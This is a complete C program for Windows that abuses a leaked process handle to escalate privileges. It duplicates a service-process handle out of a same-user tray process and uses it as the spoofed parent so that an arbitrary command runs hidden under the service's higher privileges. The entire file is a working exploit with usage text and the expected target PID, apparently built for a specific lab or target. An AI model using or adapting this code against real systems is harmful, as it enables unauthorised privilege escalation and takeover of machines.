// Kali: x86_64-w64-mingw32-gcc -municode -O2 -o spawn.exe spawn.c
#define _WIN32_WINNT 0x0601
#include <windows.h>
#include <stdlib.h>
#include <wchar.h>
#include <stdio.h>

int wmain(int argc, wchar_t **argv) {
    if (argc < 4) {
        wprintf(L"usage: %s <trayPID> <remoteHandleHex> \"<command>\"\n", argv[0]);
        return 1;
    }

    DWORD    trayPid = wcstoul(argv[1], NULL, 10);

    unsigned long long tmp = 0;
    swscanf(argv[2], L"%llx", &tmp);          // parse the handle value as hex
    HANDLE   remoteH = (HANDLE)(ULONG_PTR)tmp;

    wchar_t *cmdline = argv[3];

    // 1. open the tray (it runs as us) with the right to pull a handle out
    HANDLE tray = OpenProcess(PROCESS_DUP_HANDLE, FALSE, trayPid);
    if (!tray) { wprintf(L"OpenProcess failed: %lu\n", GetLastError()); return 1; }

    // 2. copy the service handle out of the tray into our own table
    HANDLE svc = NULL;
    if (!DuplicateHandle(tray, remoteH, GetCurrentProcess(), &svc,
                         0, FALSE, DUPLICATE_SAME_ACCESS)) {
        wprintf(L"DuplicateHandle failed: %lu\n", GetLastError());
        return 1;
    }
    wprintf(L"handle points to PID %lu\n", GetProcessId(svc));   // expect 2356

    // 3. attribute list naming svc as the parent process
    SIZE_T size = 0;
    InitializeProcThreadAttributeList(NULL, 1, 0, &size);
    LPPROC_THREAD_ATTRIBUTE_LIST attr =
        (LPPROC_THREAD_ATTRIBUTE_LIST)HeapAlloc(GetProcessHeap(), 0, size);
    if (!attr) { wprintf(L"HeapAlloc failed\n"); return 1; }
    InitializeProcThreadAttributeList(attr, 1, 0, &size);
    UpdateProcThreadAttribute(attr, 0, PROC_THREAD_ATTRIBUTE_PARENT_PROCESS,
                              &svc, sizeof(HANDLE), NULL, NULL);

    STARTUPINFOEXW si = {0};
    si.StartupInfo.cb = sizeof(si);
    si.lpAttributeList = attr;
    PROCESS_INFORMATION pi = {0};

    wchar_t cl[2048];
    wcsncpy(cl, cmdline, 2047);               // CreateProcessW may edit its buffer
    cl[2047] = L'\0';

    if (!CreateProcessW(NULL, cl, NULL, NULL, FALSE,
                        EXTENDED_STARTUPINFO_PRESENT | CREATE_NO_WINDOW,
                        NULL, NULL, &si.StartupInfo, &pi)) {
        wprintf(L"CreateProcess failed: %lu\n", GetLastError());
        return 1;
    }
    wprintf(L"spawned PID %lu as child of 2356\n", pi.dwProcessId);
    WaitForSingleObject(pi.hProcess, 15000);

    DeleteProcThreadAttributeList(attr);
    HeapFree(GetProcessHeap(), 0, attr);
    return 0;
}
